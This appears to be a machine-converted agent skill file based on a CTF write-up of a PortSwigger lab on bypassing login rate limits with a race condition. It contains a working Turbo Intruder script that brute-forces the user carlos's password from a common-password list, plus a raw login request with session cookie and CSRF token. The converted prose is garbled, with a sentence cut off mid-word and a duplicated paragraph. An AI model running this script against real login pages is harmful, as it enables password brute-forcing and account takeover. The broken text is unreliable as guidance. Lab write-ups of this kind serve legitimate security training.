---
id: challenge-bypassing-rate-limits-via-race-conditions-7d58e6
name: Bypassing rate limits via race conditions
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing rate limits via race conditions! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [bypassing rate limits via race conditions, csrf, unknown, bypassing, rate, limits, race, conditions]
tools: [burpsuite, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-d59785ec6ce8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Bypassing rate limits via race conditions

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-d59785ec6ce8.json` (`TECH-23D6C4F3B77080FD`)
**Source validation:** `imported`

## When to use

- Bypassing rate limits via race conditions
- csrf
- Unknown

## Steps

### 1. Background

This lab's login mechanism uses rate limiting to defend against brute-force attacks. However, this can be bypassed due to a race condition. To solve the lab: 1. Work out how to exploit the race condition to bypass the rate limit. 2. Successfully brute-force the password for the user carlos. 3. Log in and access the admin panel. 4. Delete the user carlos. You can log in to your account with the following credentials: wiener:peter. You should use the following list of potential passwords: Note Sol Documented artifact: 123123 abc123 football monkey letmein shadow master 666666 qwertyuiop 123321 mustang 123456 password 12345678 qwerty 123456789 12345 1234 111111 1234567 dragon 1234567890 michael x654321 superman 1qaz2wsx baseball 7777777 121212 000000

### 2. Exploitation

Now, we can use "Turbo Intruder" to brute force carlos's password with bypassing rate limiting via race condition: In the Python editor, choose the examples/race-single-packet-attack.py Python template: In order to make it brute force user carlos's password, we'll need to modify the template to: And add %s string formatting placeholder in the password POST parameter in the HTTP request: Then launch the attack: In here, we found that there's a HTTP status code "302 Found", which means this reques

```python
def queueRequests(target, wordlists):

    # if the target supports HTTP/2, use engine=Engine.BURP2 to trigger the single-packet attack
    # if they only support HTTP/1, use Engine.THREADED or Engine.BURP instead
    # for more information, check out https://portswigger.net/research/smashing-the-state-machine
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )

    wordlist = ['123123', 'abc123', 'football', 'monkey', 'letmein', 'shadow', 'master', '666666', 'qwertyuiop', '123321', 'mustang', '123456', 'password', '12345678', 'qwerty', '123456789', '12345', '1234', '111111', '1234567', 'dragon', '1234567890', 'michael', 'x654321', 'superman', '1qaz2wsx', 'baseball', '7777777', '121212', '000000']
    # the 'gate' argument withholds the final byte of each request until openGate is invoked
    for password in wordlist:
        engine.queue(target.req, password, gate='race1')

    # once every 'race1' tagged request has been queued
    # invoke engine.openGate() to send them in sync
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### 3. Exploitation (command 2)

Now, we can use "Turbo Intruder" to brute force carlos's password with bypassing rate limiting via race condition: In the Python editor, choose the examples/race-single-packet-attack.py Python template: In order to make it brute force user carlos's password, we'll need to modify the template to: And add %s string formatting placeholder in the password POST parameter in the HTTP request: Then launch the attack: In here, we found that there's a HTTP status code "302 Found", which means this reques Documented artifact: POST /login HTTP/2 Host: 0a8700c60427bda288e290c7001500b5.web-security-academy.net Cookie: session=4EAp3UZ022KeX6D50w7FESJoixZtTh5s csrf=dL20kaRyH4RJaFOtxT5KbhLdJtVIZYwe&username=carlos&password=%s

## Placeholders to review

`BURP2`, `THREADED`, `BURP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
